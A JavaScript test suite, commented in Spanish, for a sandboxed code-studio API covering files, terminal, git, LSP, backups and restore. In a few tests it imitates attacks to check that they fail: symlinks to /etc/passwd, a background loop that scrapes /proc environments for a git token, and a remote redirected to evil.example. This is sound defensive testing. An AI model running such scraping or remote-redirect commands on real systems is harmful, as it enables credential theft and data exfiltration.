/**
 * API completo sobre sandboxes remotos. Por defecto simula el proveedor con contenedores Docker
 * (imagen python-3.13); con `npm run test:railway` usa Railway de verdad y crea máquinas de pago.
 */
import assert from "node:assert/strict";
import { execFile, spawn } from "node:child_process";
import { randomUUID } from "node:crypto";
import { after, before, test } from "node:test";
import { promisify } from "node:util";
import { loadConfig } from "../../src/config.js";
import { HttpError } from "../../src/lib/http.js";
import { agentCommand } from "../../src/services/agent-client.js";
import { createRailwayProvider } from "../../src/services/railway-provider.js";
import { connect, jwt, startApp } from "../helpers.js";
import { startGitServer } from "./git-server.js";

const live = process.env.STUDIO_TEST_RAILWAY === "1";
const docker = (...args) => promisify(execFile)("docker", args);
const boxes = new Set();
const local = {
  async create() {
    const id = `dakinis-studio-box-${randomUUID()}`;
    await docker("run", "-d", "--rm", "--init", "-u", "0", "--network", "none", "--name", id, "--entrypoint", "sleep", "dakinis/runtime-python:3.13", "600");
    boxes.add(id);
    await docker("exec", id, "chown", "0:0", "/workspace");
    return id;
  },
  // Como en Railway, la máquina de un solo uso sí tiene red; monta la CA del remoto de pruebas.
  async createOnce() {
    const id = `dakinis-studio-box-${randomUUID()}`;
    await docker("run", "-d", "--rm", "--init", "-u", "0", "--name", id, "-v", `${remote.ca}:/ca.pem:ro`, "--entrypoint", "sleep", "dakinis/runtime-python:3.13", "600");
    boxes.add(id);
    once.push(id);
    return { id, env: { GIT_SSL_CAINFO: "/ca.pem" } };
  },
  async open(id) {
    if (!boxes.has(id)) throw new HttpError(410, "workspace_lost");
    const child = spawn("docker", ["exec", "-i", id, "sh", "-c", agentCommand()]);
    child.stderr.on("data", (d) => console.error(String(d)));
    return { input: child.stdin, output: child.stdout };
  },
  async destroy(id) {
    await docker("rm", "-f", id);
    boxes.delete(id);
  },
  status: async () => "running",
  exists: async (id) => boxes.has(id),
};

let app, id, remote;
const once = [];
const env = {
  STUDIO_RUNTIME_BACKEND: "railway",
  STUDIO_RAILWAY_TOKEN: process.env.STUDIO_RAILWAY_TOKEN ?? "local",
  STUDIO_RAILWAY_DESTROY_MINUTES: "20",
};
const S = () => `/v1/sessions/${id}`;
const ops = (list, extra) => app.api("POST", `${S()}/files/ops`, { ops: list, ...extra });
const read = (path) => app.api("GET", `${S()}/files/read?path=${encodeURIComponent(path)}`);
const start = (dataDir, extra) => startApp({ ...env, ...extra }, dataDir, live ? {} : { provider: local });

async function terminal(ws, reqId) {
  ws.send({ channel: "terminal", type: "open", reqId, sessionId: id, cols: 91, rows: 30 });
  const opened = await ws.until((m) => m.reqId === reqId, 30_000);
  assert.ok(opened.terminalId, JSON.stringify(opened));
  const { terminalId } = opened;
  const text = () => ws.inbox.filter((m) => m.terminalId === terminalId).map((m) => m.data ?? "").join("");
  return {
    terminalId, text,
    async run(command, mark) {
      ws.send({ channel: "terminal", type: "input", sessionId: id, terminalId, data: `${command}; echo ${mark}-$((40+2))\n` });
      await ws.until(() => text().includes(`${mark}-42`), 30_000);
      return text();
    },
  };
}

before(async () => {
  app = await start();
  id = (await app.api("POST", "/v1/sessions", { name: "remoto", runtimeId: live ? "node-22" : "python-3.13" })).body.id;
});
after(async () => {
  const r = await app.api("DELETE", `${S()}?purge=true`);
  await app.cleanup();
  for (const box of boxes) await local.destroy(box);
  assert.equal(r.status, 204, JSON.stringify(r.body));
});

test("archivos: revisiones, conflictos, árbol, mover y borrar", async () => {
  assert.equal((await app.api("GET", `${S()}/runtime`)).body.status, "not_created");
  const first = await ops([{ op: "write", path: "src/ñ.ts", content: "uno\n", baseRevision: 0 }]);
  assert.deepEqual(first.body.files, { "src/ñ.ts": 1 }, JSON.stringify(first.body));
  assert.equal((await ops([{ op: "write", path: "src/ñ.ts", content: "x", baseRevision: 0 }])).status, 409);
  await ops([{ op: "patch", path: "src/ñ.ts", patch: "@@ -1 +1,2 @@\n uno\n+dos\n", baseRevision: 1 }]);
  const f = (await read("src/ñ.ts")).body;
  assert.deepEqual([f.content, f.revision, f.languageId], ["uno\ndos\n", 2, "typescript"]);
  // Dos escrituras simultáneas sobre la misma revisión: gana una y la otra se rechaza.
  const race = await Promise.all(["a", "b"].map((content) => ops([{ op: "write", path: "src/ñ.ts", content, baseRevision: 2 }])));
  assert.deepEqual(race.map((r) => r.status).sort(), [200, 409]);

  await ops([{ op: "write", path: "d/node_modules/m/i.js", content: "1" }, { op: "write", path: "d/x.js", content: "1" }]);
  assert.equal((await ops([{ op: "move", from: "d/x.js", to: "e/f/y.js" }])).status, 200);
  assert.equal((await ops([{ op: "move", from: "e", to: "d" }])).status, 409);
  assert.equal((await ops([{ op: "mkdir", path: "vacia" }])).status, 200);
  const { root } = (await app.api("GET", `${S()}/files/tree`)).body;
  assert.deepEqual(root.children.map((n) => n.name), ["d", "e", "src", "vacia"]);
  assert.equal(root.children[0].children[0].lazy, true);
  assert.equal(root.children[1].children[0].children[0].path, "e/f/y.js");
  assert.equal((await app.api("GET", `${S()}/files/tree?path=d/node_modules`)).body.root.children[0].children[0].path, "d/node_modules/m/i.js");
  assert.equal((await app.api("GET", `${S()}/files/tree?path=nada`)).status, 404);
  assert.equal((await ops([{ op: "remove", path: "e" }])).status, 200);
  assert.equal((await read("e/f/y.js")).status, 404);
  const big = "ñ€😀\n".repeat(170_000);
  assert.equal((await ops([{ op: "write", path: "grande.txt", content: big }])).status, 200);
  assert.ok((await read("grande.txt")).body.content === big);
  assert.equal((await ops([{ op: "write", path: "../x", content: "x" }])).status, 400);
  assert.equal((await ops([{ op: "write", path: "src", content: "x" }])).status, 409);
});

test("terminal: PTY, cambios externos, enlaces simbólicos y archivos especiales", async () => {
  const ws = await connect(app.port);
  const t = await terminal(ws, 1);
  assert.match(await t.run("stty size; pwd", "A"), /30 91\s+\/workspace/);
  await t.run("echo externo > src/ñ.ts; ln -s /etc fuera; ln -s /etc/passwd p; mkfifo tubo; head -c 3000000 /dev/zero > grande; chmod +x d; echo x > e.sh; chmod 755 e.sh", "B");
  assert.equal((await ops([{ op: "write", path: "src/ñ.ts", content: "z", baseRevision: 3 }])).status, 409);
  assert.equal((await read("src/ñ.ts")).body.content, "externo\n");
  assert.deepEqual(
    await Promise.all(["fuera/passwd", "p", "tubo", "grande"].map(async (p) => (await read(p)).status)), [400, 400, 409, 413]);
  assert.equal((await ops([{ op: "write", path: "fuera/x", content: "x" }])).status, 400);
  await ops([{ op: "write", path: "e.sh", content: "y" }]);
  assert.match(await t.run("stat -c %a e.sh", "C"), /755\r?\nC-42/);
  assert.equal((await ops([{ op: "remove", path: "fuera" }])).status, 200);
  assert.match(await t.run("test -s /etc/passwd && echo in''tacto", "D"), /intacto\r?\nD-42/);
  assert.match(await t.run(live ? "node -v" : "python3 -V", "E"), live ? /v22\.[\d.]+\r?\nE-42/ : /Python 3\.13/);
  ws.send({ channel: "terminal", type: "close", sessionId: id, terminalId: t.terminalId });
  await ws.until((m) => m.type === "exit" && m.terminalId === t.terminalId);
  ws.ws.close();
});

test("git con token: clonar, push y pull a través de una máquina de un solo uso", { skip: live }, async () => {
  const token = "tok-secreto-123";
  remote = await startGitServer({ token });
  const main = id;
  try {
    id = (await app.api("POST", "/v1/sessions", { name: "g", runtimeId: "python-3.13", repoUrl: remote.url })).body.id;
    const post = (action, body) => app.api("POST", `${S()}/git/${action}`, body);
    const credentials = { token };
    const denied = await post("setup", { credentials: { token: "malo" } });
    assert.equal(denied.status, 422, JSON.stringify(denied.body));
    assert.doesNotMatch(JSON.stringify(denied.body), /malo/);
    await app.api("DELETE", `${S()}?purge=true`);
    id = (await app.api("POST", "/v1/sessions", { name: "g", runtimeId: "python-3.13", repoUrl: remote.url })).body.id;
    const clone = await post("setup", { credentials });
    assert.deepEqual([clone.status, clone.body.branch, clone.body.upstream], [200, "main", "origin/main"], JSON.stringify(clone.body));

    // El workspace vigila sus procesos: no debe ver el token en ninguna operación.
    const ws = await connect(app.port);
    const t = await terminal(ws, 1);
    await t.run(`{ (X=tok-secreto-control sleep 60 & while :; do cat /proc/[0-9]*/environ /proc/[0-9]*/cmdline 2>/dev/null | tr '\\0' '\\n' | grep 'tok-secret[o]' >> /tmp/robo; done) >/dev/null 2>&1 & }`, "A");
    await t.run("head -c 9000000 /dev/urandom > azar", "B");
    assert.equal((await post("commit", { message: "desde studio" })).body.ahead, 1);
    const push = await post("push", { credentials });
    assert.deepEqual([push.status, push.body.ahead], [200, 0], JSON.stringify(push.body));
    assert.equal(remote.git("-C", "repo.git", "log", "-1", "--format=%s", "main"), "desde studio");
    remote.git("-C", "repo.git", "fsck", "--strict");

    const commit = (message) => {
      remote.git("-C", "seed", "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "--allow-empty", "-m", message);
      remote.git("-C", "seed", "push", "-q", "origin", "HEAD:main");
    };
    remote.git("-C", "seed", "pull", "-q", "origin", "main");
    commit("remoto");
    assert.equal((await post("pull", { credentials })).status, 200);
    assert.equal((await post("pull", { credentials })).status, 200, "pull sin novedades");
    assert.equal((await app.api("GET", `${S()}/git/log`)).body.items[0].subject, "remoto");
    commit("otro");
    await ops([{ op: "write", path: "b.txt", content: "b" }]);
    await post("commit", { message: "divergente" });
    assert.equal((await post("push", { credentials })).status, 422);
    assert.equal((await post("pull", { credentials })).status, 422);
    assert.match(await t.run("sort -u /tmp/robo; grep -rl tok-secret[o]-1 .git || echo limpio", "C"), /tok-secreto-control\r?\nlimpio/);
    assert.doesNotMatch(t.text(), /tok-secreto-123/);
    await t.run("git remote set-url origin https://evil.example/x.git", "D");
    assert.equal((await post("push", { credentials })).body.error, "remote_not_allowed");
    ws.ws.close();
    assert.ok(once.length >= 6);
    assert.deepEqual(once.filter((box) => boxes.has(box)), [], "máquinas de un solo uso sin borrar");
  } finally {
    await app.api("DELETE", `${S()}?purge=true`);
    id = main;
    remote.close();
  }
});

test("git con token en Railway: clonar y actualizar un repositorio público", { skip: !live }, async () => {
  const main = id;
  try {
    // GitHub no pide el token en un repositorio público, así que no llega a enviarse.
    const repoUrl = "https://github.com/octocat/Hello-World";
    id = (await app.api("POST", "/v1/sessions", { name: "g", runtimeId: "node-22", repoUrl, branch: "master" })).body.id;
    const credentials = { token: "no-es-un-token" };
    const clone = await app.api("POST", `${S()}/git/setup`, { credentials });
    assert.deepEqual([clone.status, clone.body.upstream], [200, "origin/master"], JSON.stringify(clone.body));
    assert.equal((await app.api("POST", `${S()}/git/pull`, { credentials })).status, 200);
    assert.equal((await read("README")).status, 200);
  } finally {
    await app.api("DELETE", `${S()}?purge=true`);
    id = main;
  }
});

test("git local: iniciar, commit e historial", async () => {
  assert.equal((await app.api("GET", `${S()}/git/status`)).body.initialized, false);
  assert.equal((await app.api("POST", `${S()}/git/setup`, {})).body.branch, "main");
  const c = await app.api("POST", `${S()}/git/commit`, { message: "uno", paths: ["src/ñ.ts"] });
  assert.equal(c.status, 200, JSON.stringify(c.body));
  assert.equal((await app.api("GET", `${S()}/git/log`)).body.items[0].subject, "uno");
});

test("LSP: diagnósticos", async () => {
  const [languageId, file, content, expected] = live
    ? ["typescript", "x.ts", "const n: number = 'x';\n", /not assignable/]
    : ["python", "x.py", "n: int = 'x'\n", /reportAssignmentType/];
  const ws = await connect(app.port);
  ws.send({ channel: "lsp", type: "open", reqId: 9, sessionId: id, languageId });
  const { lspId } = await ws.until((m) => m.reqId === 9);
  const rpc = (msg) => ws.send({ channel: "lsp", type: "message", sessionId: id, lspId, message: JSON.stringify({ jsonrpc: "2.0", ...msg }) });
  const parsed = (m) => (m.channel === "lsp" && m.type === "message" ? JSON.parse(m.message) : {});
  const workspaceFolders = [{ uri: "file:///workspace", name: "w" }];
  rpc({ id: 1, method: "initialize", params: { processId: null, rootUri: "file:///workspace", workspaceFolders, capabilities: { textDocument: { publishDiagnostics: {} } } } });
  await ws.until((m) => parsed(m).id === 1 && parsed(m).result, 30_000);
  rpc({ method: "initialized", params: {} });
  rpc({ method: "textDocument/didOpen", params: { textDocument: { uri: `file:///workspace/${file}`, languageId, version: 1, text: content } } });
  const d = await ws.until((m) => parsed(m).params?.diagnostics?.length, 40_000);
  assert.match(d.message, expected);
  ws.ws.close();
});

test("sin permiso de runtime no se puede encender la máquina leyendo archivos", async () => {
  const other = await start(undefined, { STUDIO_RUNTIME_ROLES: "admin" });
  const token = jwt({ role: "x" });
  const s = (await other.api("POST", "/v1/sessions", { name: "x", runtimeId: "node-22" }, { token })).body;
  for (const path of ["files/tree", "files/read?path=a"]) {
    assert.equal((await other.api("GET", `/v1/sessions/${s.id}/${path}`, undefined, { token })).status, 403);
  }
  assert.equal((await other.api("POST", `/v1/sessions/${s.id}/files/ops`, { ops: [{ op: "write", path: "a", content: "" }] }, { token })).status, 403);
  await other.cleanup();
});

test("al reiniciar el API se recuperan archivos y revisiones de la misma máquina", async () => {
  const before = (await read("src/ñ.ts")).body;
  assert.equal(before.content, "externo\n");
  await app.stop();
  app = await start(app.dataDir);
  assert.deepEqual((await read("src/ñ.ts")).body, before);
  const view = (await app.api("GET", S())).body;
  assert.equal(view.sandboxId, undefined);
});

test("sin actividad se corta el agente aunque un proceso siga escribiendo", async () => {
  await app.stop();
  app = await start(app.dataDir, { STUDIO_IDLE_MINUTES: "0.05" });
  const ws = await connect(app.port);
  const t = await terminal(ws, 1);
  ws.send({ channel: "terminal", type: "input", sessionId: id, terminalId: t.terminalId, data: "while :; do echo ruido; sleep 0.1; done\n" });
  await ws.until((m) => m.type === "exit" && m.terminalId === t.terminalId, 15_000);
  ws.ws.close();
  assert.equal((await read("src/ñ.ts")).status, 200, "la siguiente petición reconecta");
  await app.stop();
  app = await start(app.dataDir);
});

test("desvincular conserva los archivos y reactivar los recupera", async () => {
  assert.equal((await app.api("DELETE", S())).status, 204);
  assert.equal((await read("src/ñ.ts")).status, 409);
  await app.api("POST", `${S()}/switch`);
  assert.equal((await read("src/ñ.ts")).body.content, "externo\n");
});

test("si la máquina desaparece se avisa y se restaura la última copia", async () => {
  const restore = () => app.api("POST", `${S()}/runtime/restore`);
  assert.equal((await restore()).body.error, "workspace_available");
  // 24 MB incompresibles: obliga a controlar el flujo al restaurar.
  const ws = await connect(app.port);
  const t = await terminal(ws, 1);
  await t.run("head -c 24000000 /dev/urandom > azar; mkdir -p node_modules/m; touch node_modules/m/i; sha1sum azar > suma", "A");
  ws.ws.close();
  const revision = (await read("e.sh")).body.revision;
  assert.equal((await app.api("DELETE", S())).status, 204); // desvincular hace la copia
  await app.api("POST", `${S()}/switch`);
  const status = (await app.api("GET", `${S()}/runtime`)).body;
  assert.ok(Date.now() - Date.parse(status.backupAt) < 60_000, JSON.stringify(status));

  const { readFileSync } = await import("node:fs");
  const lost = JSON.parse(readFileSync(`${app.dataDir}/sessions/${id}/session.json`, "utf8")).sandboxId;
  if (live) await createRailwayProvider({ config: loadConfig({ ...env, STUDIO_DATA_DIR: app.dataDir }).runtime, runtimes: new Map() }).destroy(lost);
  else await local.destroy(lost);
  let r;
  for (let i = 0; i < 10; i++) {
    r = await app.api("GET", `${S()}/files/tree`);
    if (r.status !== 503) break;
    await new Promise((done) => setTimeout(done, 1000));
  }
  assert.deepEqual([r.status, r.body.error], [410, "workspace_lost"], JSON.stringify(r.body));
  assert.equal((await app.api("GET", `${S()}/runtime`)).body.status, "lost");

  const restored = await restore();
  assert.equal(restored.status, 200, JSON.stringify(restored.body));
  assert.deepEqual([(await read("e.sh")).body.content, (await read("e.sh")).body.revision], ["y", revision]);
  assert.equal((await app.api("GET", `${S()}/git/log`)).body.items[0].subject, "uno");
  const again = await connect(app.port);
  const t2 = await terminal(again, 1);
  assert.match(await t2.run("sha1sum -c suma; ls -d node_modules; stat -c %a e.sh", "B"), /azar: OK[\s\S]*No such file[\s\S]*755/);
  again.ws.close();
});

test("copia periódica mientras se trabaja; una copia fallida conserva la anterior", async () => {
  await app.stop();
  app = await start(app.dataDir, { STUDIO_BACKUP_MINUTES: "0.02" });
  const at = async () => (await app.api("GET", `${S()}/runtime`)).body.backupAt;
  const waitNew = async (prev, ms) => {
    const end = Date.now() + ms;
    while (Date.now() < end && (await at()) === prev) await new Promise((r) => setTimeout(r, 300));
    return at();
  };
  const first = await at();
  await ops([{ op: "write", path: "nuevo.txt", content: "1" }]);
  await new Promise((r) => setTimeout(r, 1500));
  await ops([{ op: "write", path: "nuevo.txt", content: "2" }]);
  const second = await waitNew(first, 20_000);
  assert.notEqual(second, first);
  await app.stop();
  app = await start(app.dataDir, { STUDIO_BACKUP_MINUTES: "0.02", STUDIO_BACKUP_MAX_MB: "1" });
  await ops([{ op: "write", path: "nuevo.txt", content: "3" }]);
  await new Promise((r) => setTimeout(r, 1500));
  await ops([{ op: "write", path: "nuevo.txt", content: "4" }]);
  assert.equal(await waitNew(second, 4000), second);
  assert.match((await app.api("GET", `${S()}/runtime`)).body.backupError, /tamaño máximo/);
  const { existsSync } = await import("node:fs");
  assert.ok(existsSync(`${app.dataDir}/sessions/${id}/backup.tgz`));
});
